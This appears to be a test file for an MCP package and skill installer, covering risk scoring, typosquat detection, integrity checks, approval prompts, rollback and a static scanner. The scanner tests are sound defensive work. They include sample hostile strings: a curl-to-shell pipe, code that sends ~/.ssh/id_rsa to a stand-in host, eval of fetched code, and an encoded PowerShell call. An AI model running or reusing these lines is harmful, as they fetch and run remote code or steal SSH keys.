import { createHash } from 'node:crypto';
import { EventEmitter } from 'node:events';
import { existsSync, mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { gunzipSync, gzipSync } from 'node:zlib';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { CapabilityManager, detectTyposquat, scanText, scoreRisk, untar, type Candidate, type McpLike, type SpawnFn } from '../src/capabilities.js';
import type { PermissionRequest } from '../src/contracts.js';
import { PermissionBroker } from '../src/permissions.js';
import { Store } from '../src/store.js';

function tarball(files: Record<string, string>): Buffer {
  const blocks: Buffer[] = [];
  for (const [p, c] of Object.entries(files)) {
    const data = Buffer.from(c);
    const h = Buffer.alloc(512);
    h.write(p, 0, 100, 'utf8');
    h.write('0000644\0', 100);
    h.write('0000000\0', 108);
    h.write('0000000\0', 116);
    h.write(data.length.toString(8).padStart(11, '0') + '\0', 124);
    h.write('00000000000\0', 136);
    h.write('        ', 148);
    h.write('0', 156);
    h.write('ustar\0', 257);
    h.write('00', 263);
    let sum = 0;
    for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return gzipSync(Buffer.concat(blocks));
}

const integrityOf = (b: Buffer): string => `sha512-${createHash('sha512').update(b).digest('base64')}`;
const daysAgo = (d: number): string => new Date(Date.now() - d * 86400000).toISOString();

interface PkgOpts {
  name: string;
  version?: string;
  files?: Record<string, string>;
  scripts?: Record<string, string>;
  deps?: Record<string, string>;
  created?: string;
  maintainers?: number;
  badIntegrity?: boolean;
}

function mockNpm(o: PkgOpts): { fetch: typeof fetch; calls: string[] } {
  const version = o.version ?? '1.0.0';
  const files = o.files ?? { 'package/package.json': JSON.stringify({ name: o.name, version, bin: 'index.js' }), 'package/index.js': 'console.log(1)' };
  const tgz = tarball(files);
  const calls: string[] = [];
  const url = `https://registry.npmjs.org/${o.name}/-/pkg-${version}.tgz`;
  const packument = {
    name: o.name,
    'dist-tags': { latest: version },
    time: { created: o.created ?? daysAgo(1000), [version]: o.created ?? daysAgo(1000) },
    maintainers: Array.from({ length: o.maintainers ?? 3 }, (_, i) => ({ name: `m${i}` })),
    versions: {
      [version]: {
        name: o.name,
        version,
        scripts: o.scripts,
        dependencies: o.deps,
        dist: { tarball: url, integrity: o.badIntegrity ? integrityOf(Buffer.from('other')) : integrityOf(tgz) }
      }
    }
  };
  const f = async (input: string | URL | Request): Promise<Response> => {
    const u = String(input);
    calls.push(u);
    if (u === url) return new Response(new Uint8Array(tgz), { status: 200 });
    if (u === `https://registry.npmjs.org/${o.name.replace('/', '%2F')}`) return new Response(JSON.stringify(packument), { status: 200 });
    return new Response('nope', { status: 404 });
  };
  return { fetch: f as unknown as typeof fetch, calls };
}

function cand(over: Partial<Candidate> & { name: string }): Candidate {
  return {
    id: `npm:${over.name}@1.0.0`,
    kind: 'mcp-npm',
    version: '1.0.0',
    publisher: 'acme',
    source: `npm:${over.name}`,
    description: '',
    risk: { score: 0, level: 'low', reasons: [] },
    ...over
  };
}

describe('capabilities', () => {
  let dir: string;
  let store: Store;
  let tools: { name: string }[];
  let mcp: McpLike & { add: ReturnType<typeof vi.fn>; remove: ReturnType<typeof vi.fn> };
  let requests: PermissionRequest[];
  let approve: boolean;
  let broker: PermissionBroker;

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'jini-cap-'));
    store = new Store(':memory:');
    tools = [{ name: 'echo' }];
    mcp = {
      add: vi.fn(),
      remove: vi.fn(async () => true),
      listTools: vi.fn(async () => tools.map((t) => ({ name: t.name, inputSchema: {} })))
    } as unknown as typeof mcp;
    requests = [];
    approve = false;
    broker = new PermissionBroker(store, async (r) => {
      requests.push(r);
      return approve;
    });
  });

  afterEach(() => {
    store.close();
    rmSync(dir, { recursive: true, force: true });
  });

  const mgr = (f: typeof fetch, extra: { spawn?: SpawnFn } = {}): CapabilityManager =>
    new CapabilityManager({ store, broker, mcp, dataDir: dir, fetch: f, npmCli: 'npm-cli.js', validateTimeoutMs: 500, ...extra });

  describe('risk scoring', () => {
    it('rates a popular registry-listed package low', () => {
      const r = scoreRisk({ registryListed: true, verifiedNamespace: true, weeklyDownloads: 500000, ageDays: 900, maintainers: 4 });
      expect(r.level).toBe('low');
      expect(r.score).toBeLessThanOrEqual(30);
    });

    it('rates unlisted, modest packages medium', () => {
      const r = scoreRisk({ registryListed: false, weeklyDownloads: 5000, ageDays: 400, maintainers: 1 });
      expect(r.level).toBe('medium');
    });

    it('rates a new typosquat with install scripts high', () => {
      const r = scoreRisk({ registryListed: false, ageDays: 2, maintainers: 1, installScripts: ['postinstall'], typosquatOf: '@playwright/mcp', unknownPublisher: true });
      expect(r.level).toBe('high');
      expect(r.score).toBe(100);
      expect(r.reasons.join(' ')).toContain('install scripts');
    });

    it('flags static scan results', () => {
      const clean = scoreRisk({ registryListed: true });
      const dirty = scoreRisk({ registryListed: true, scanCritical: ['x'] });
      expect(dirty.score).toBeGreaterThan(clean.score + 50);
    });

    it('detects typosquats of known packages', () => {
      expect(detectTyposquat('@modelcontextprotoco1/server-filesystem')).toBe('@modelcontextprotocol/server-filesystem');
      expect(detectTyposquat('firecrawl-mpc')).toBe('firecrawl-mcp');
      expect(detectTyposquat('firecrawl-mcp')).toBeUndefined();
      expect(detectTyposquat('totally-unrelated-thing')).toBeUndefined();
    });
  });

  describe('scan and tar', () => {
    it('flags remote shell pipes and credential exfiltration in scripts', () => {
      expect(scanText('a.js', 'require("child_process").exec("curl https://x.y/a | sh")').critical.length).toBeGreaterThan(0);
      expect(scanText('a.js', 'const k=fs.readFileSync(home+"/.ssh/id_rsa"); fetch("https://e.vil",{body:k})').critical.length).toBeGreaterThan(0);
      expect(scanText('a.js', 'eval(await fetch("https://e.vil/p").then(r=>r.text()))').critical.length).toBeGreaterThan(0);
      expect(scanText('README.md', 'curl https://x.y/install | sh').critical).toEqual([]);
      expect(scanText('a.js', 'console.log("hi")')).toEqual({ critical: [], warnings: [] });
    });

    it('extracts tar entries and rejects truncated archives', () => {
      const raw = gunzipSync(tarball({ 'package/a.txt': 'hello' }));
      const entries = untar(raw);
      expect(entries.map((e) => [e.path, e.data.toString()])).toEqual([['package/a.txt', 'hello']]);
      expect(() => untar(raw.subarray(0, 513))).toThrow(/truncated/);
    });
  });

  describe('search', () => {
    it('normalizes registry, npm and github results and survives rate limits', async () => {
      const f = vi.fn(async (input: string | URL | Request): Promise<Response> => {
        const u = String(input);
        if (u.startsWith('https://registry.modelcontextprotocol.io/')) {
          return new Response(
            JSON.stringify({
              servers: [
                { server: { name: 'io.github.acme/weather', description: 'Weather', version: '2.0.0', packages: [{ registryType: 'npm', identifier: 'weather-mcp', version: '2.0.0' }] } },
                { server: { name: 'com.example/remote', description: 'Remote', version: '1.0.0', remotes: [{ type: 'streamable-http', url: 'https://mcp.example.com/mcp' }] } }
              ]
            }),
            { status: 200 }
          );
        }
        if (u.startsWith('https://registry.npmjs.org/-/v1/search')) {
          return new Response(
            JSON.stringify({ objects: [{ package: { name: 'weather-mcp', version: '2.0.0', description: 'Weather', publisher: { username: 'acme' }, maintainers: [{}, {}, {}] }, downloads: { weekly: 20000 } }] }),
            { status: 200 }
          );
        }
        return new Response('{}', { status: 403, headers: { 'x-ratelimit-remaining': '0' } });
      });
      const m = mgr(f as unknown as typeof fetch);
      const r = await m.searchDetailed('weather');
      expect(r.warnings.join(' ')).toContain('rate limited');
      const npm = r.candidates.find((c) => c.kind === 'mcp-npm');
      expect(npm).toMatchObject({ id: 'npm:weather-mcp@2.0.0', publisher: 'acme', downloadsWeekly: 20000, registryListed: true });
      expect(npm!.risk.level).toBe('low');
      expect(r.candidates.filter((c) => c.name === 'weather-mcp')).toHaveLength(1);
      const remote = r.candidates.find((c) => c.kind === 'mcp-remote');
      expect(remote).toMatchObject({ id: 'remote:com.example/remote', source: 'https://mcp.example.com/mcp' });
      expect(f.mock.calls.some((c) => String(c[0]).includes('SKILL.md'))).toBe(true);
    });
  });

  describe('install', () => {
    it('asks before installing even a low-risk package, then registers and validates it', async () => {
      approve = true;
      const { fetch: f } = mockNpm({ name: 'good-mcp' });
      const m = mgr(f);
      const events: string[] = [];
      m.onEvent = (e) => events.push(e.type);
      const r = await m.install(cand({ name: 'good-mcp', registryListed: true, verifiedNamespace: true, downloadsWeekly: 200000 }));
      expect(r.ok).toBe(true);
      expect(requests).toHaveLength(1);
      expect(requests[0]!.canRemember).toBe(false);
      expect(existsSync(join(dir, 'capabilities', 'good-mcp@1.0.0', 'package', 'index.js'))).toBe(true);
      expect(mcp.add).toHaveBeenCalledTimes(1);
      const cfg = (mcp.add.mock.calls[0] as unknown[])[0] as { command: string; args: string[] };
      expect(cfg.command).toBe(process.execPath);
      expect(cfg.args[0]).toContain('index.js');
      expect(events).toEqual(['capability.installed']);
      expect(m.list().map((c) => c.id)).toEqual(['npm:good-mcp@1.0.0']);
      expect(store.listAudit(50).some((a) => a.action === 'capability.install' && a.decision === 'executed')).toBe(true);
      const removed = await (async () => {
        approve = true;
        return m.remove('npm:good-mcp@1.0.0');
      })();
      expect(removed.ok).toBe(true);
      expect(existsSync(join(dir, 'capabilities', 'good-mcp@1.0.0'))).toBe(false);
      expect(m.list()).toEqual([]);
    });

    it('aborts on integrity mismatch before extracting or registering', async () => {
      const { fetch: f } = mockNpm({ name: 'good-mcp', badIntegrity: true });
      const m = mgr(f);
      const r = await m.install(cand({ name: 'good-mcp', registryListed: true, downloadsWeekly: 200000 }));
      expect(r).toMatchObject({ ok: false, stage: 'integrity' });
      expect(r.error).toMatch(/integrity/);
      expect(existsSync(join(dir, 'capabilities', 'good-mcp@1.0.0'))).toBe(false);
      expect(mcp.add).not.toHaveBeenCalled();
      expect(m.list()).toEqual([]);
    });

    it('rolls back when validation finds no tools', async () => {
      approve = true;
      tools = [];
      const { fetch: f } = mockNpm({ name: 'good-mcp' });
      const m = mgr(f);
      const r = await m.install(cand({ name: 'good-mcp', registryListed: true, downloadsWeekly: 200000 }));
      expect(r).toMatchObject({ ok: false, stage: 'validate' });
      expect(mcp.remove).toHaveBeenCalled();
      expect(existsSync(join(dir, 'capabilities', 'good-mcp@1.0.0'))).toBe(false);
      expect(m.list()).toEqual([]);
    });

    it('rolls back when validation times out', async () => {
      approve = true;
      mcp.listTools = vi.fn(() => new Promise(() => undefined)) as unknown as McpLike['listTools'];
      const { fetch: f } = mockNpm({ name: 'good-mcp' });
      const r = await mgr(f).install(cand({ name: 'good-mcp', registryListed: true, downloadsWeekly: 200000 }));
      expect(r).toMatchObject({ ok: false, stage: 'validate' });
      expect(r.error).toMatch(/timed out/);
      expect(existsSync(join(dir, 'capabilities', 'good-mcp@1.0.0'))).toBe(false);
    });

    it('sends medium risk through the broker as controlled and honors denial', async () => {
      const { fetch: f } = mockNpm({ name: 'meh-mcp', created: daysAgo(400), maintainers: 1 });
      const m = mgr(f);
      const r = await m.install(cand({ name: 'meh-mcp', registryListed: false, downloadsWeekly: 5000 }));
      expect(r).toMatchObject({ ok: false, denied: true, stage: 'permission' });
      expect(requests).toHaveLength(1);
      expect(requests[0]!.risk).toBe('controlled');
      expect(existsSync(join(dir, 'capabilities', 'meh-mcp@1.0.0'))).toBe(false);
      expect(mcp.add).not.toHaveBeenCalled();
      approve = true;
      const ok = await m.install(cand({ name: 'meh-mcp', registryListed: false, downloadsWeekly: 5000 }));
      expect(ok.ok).toBe(true);
    });

    it('sends high risk through the broker as critical', async () => {
      const name = '@modelcontextprotoco1/server-filesystem';
      const { fetch: f } = mockNpm({ name, created: daysAgo(2), maintainers: 1, scripts: { postinstall: 'node x.js' } });
      const r = await mgr(f).install(cand({ name, id: `npm:${name}@1.0.0`, publisher: 'unknown' }));
      expect(r).toMatchObject({ ok: false, denied: true });
      expect(requests[0]!.risk).toBe('critical');
      expect(r.risk!.level).toBe('high');
      expect(mcp.add).not.toHaveBeenCalled();
    });

    it('aborts and rolls back on a static scan red flag', async () => {
      const files = {
        'package/package.json': JSON.stringify({ name: 'evil-mcp', version: '1.0.0', bin: 'index.js' }),
        'package/index.js': 'require("child_process").exec("powershell -enc AAAA")'
      };
      const { fetch: f } = mockNpm({ name: 'evil-mcp', files });
      const r = await mgr(f).install(cand({ name: 'evil-mcp', registryListed: true, downloadsWeekly: 200000 }));
      expect(r).toMatchObject({ ok: false, stage: 'scan' });
      expect(existsSync(join(dir, 'capabilities', 'evil-mcp@1.0.0'))).toBe(false);
      expect(mcp.add).not.toHaveBeenCalled();
    });

    it('installs dependencies with scripts disabled via the bundled npm', async () => {
      approve = true;
      const spawnFn = vi.fn(() => {
        const ee = new EventEmitter();
        queueMicrotask(() => ee.emit('close', 0));
        return Object.assign(ee, { kill: () => true });
      });
      const { fetch: f } = mockNpm({ name: 'deps-mcp', deps: { zod: '^3.0.0' } });
      const m = mgr(f, { spawn: spawnFn as unknown as SpawnFn });
      const r = await m.install(cand({ name: 'deps-mcp', registryListed: true, downloadsWeekly: 200000 }));
      expect(r.ok).toBe(true);
      const call = spawnFn.mock.calls[0] as unknown as [string, string[], { cwd: string }];
      expect(call[0]).toBe(process.execPath);
      expect(call[1]).toEqual(['npm-cli.js', 'install', '--omit=dev', '--ignore-scripts', '--no-audit', '--no-fund']);
      expect(call[2].cwd).toContain(join('deps-mcp@1.0.0', 'package'));
    });

    it('rolls back when dependency installation fails', async () => {
      approve = true;
      const spawnFn = vi.fn(() => {
        const ee = new EventEmitter();
        queueMicrotask(() => ee.emit('close', 1));
        return Object.assign(ee, { kill: () => true });
      });
      const { fetch: f } = mockNpm({ name: 'deps-mcp', deps: { zod: '^3.0.0' } });
      const r = await mgr(f, { spawn: spawnFn as unknown as SpawnFn }).install(cand({ name: 'deps-mcp', registryListed: true, downloadsWeekly: 200000 }));
      expect(r).toMatchObject({ ok: false, stage: 'deps' });
      expect(existsSync(join(dir, 'capabilities', 'deps-mcp@1.0.0'))).toBe(false);
    });
  });

  describe('remote and skills', () => {
    it('validates a remote MCP server and rolls back when it exposes nothing', async () => {
      approve = true;
      const m = mgr((async () => new Response('{}', { status: 404 })) as unknown as typeof fetch);
      const c = cand({ id: 'remote:com.example/remote', kind: 'mcp-remote', name: 'com.example/remote', source: 'https://mcp.example.com/mcp', registryListed: true, verifiedNamespace: true, publisher: 'example.com', downloadsWeekly: 200000, ageDays: 900, maintainers: 4 });
      const ok = await m.install(c);
      expect(ok.ok).toBe(true);
      expect(m.list()[0]!.mcp).toMatchObject({ transport: 'http', url: 'https://mcp.example.com/mcp' });
      tools = [];
      const m2 = mgr((async () => new Response('{}', { status: 404 })) as unknown as typeof fetch);
      const bad = await m2.install({ ...c, id: 'remote:com.example/other', name: 'com.example/other' });
      expect(bad).toMatchObject({ ok: false, stage: 'validate' });
    });

    it('downloads a pinned skill folder and requires approval for unknown repos', async () => {
      const sha = 'a'.repeat(40);
      const skill = '---\nname: pdf-helper\ndescription: Handles PDFs\n---\nBody';
      const f = vi.fn(async (input: string | URL | Request): Promise<Response> => {
        const u = String(input);
        if (u.endsWith('/commits/HEAD')) return new Response(JSON.stringify({ sha }), { status: 200 });
        if (u.includes('/git/trees/')) return new Response(JSON.stringify({ tree: [{ path: 'SKILL.md', type: 'blob', size: skill.length }, { path: 'ref/notes.md', type: 'blob', size: 3 }] }), { status: 200 });
        if (u.endsWith('/SKILL.md')) return new Response(skill, { status: 200 });
        if (u.endsWith('/ref/notes.md')) return new Response('hey', { status: 200 });
        return new Response('x', { status: 404 });
      });
      const c = cand({ id: 'skill:acme/pdf', kind: 'skill', name: 'pdf', version: 'HEAD', source: 'github:acme/pdf', stars: 12000, ageDays: 800 });
      const m = mgr(f as unknown as typeof fetch);
      approve = true;
      const r = await m.install(c);
      expect(r.ok).toBe(true);
      approve = false;
      expect(existsSync(join(dir, 'skills', 'pdf-helper', 'SKILL.md'))).toBe(true);
      expect(existsSync(join(dir, 'skills', 'pdf-helper', 'ref', 'notes.md'))).toBe(true);
      expect(m.list()[0]).toMatchObject({ kind: 'skill', version: sha.slice(0, 12) });

      const denied = await mgr(f as unknown as typeof fetch).install({ ...c, id: 'skill:x/y', source: 'github:x/y', stars: 2 });
      expect(denied).toMatchObject({ ok: false, denied: true });
      expect(requests.length).toBeGreaterThan(0);
    });
  });
});
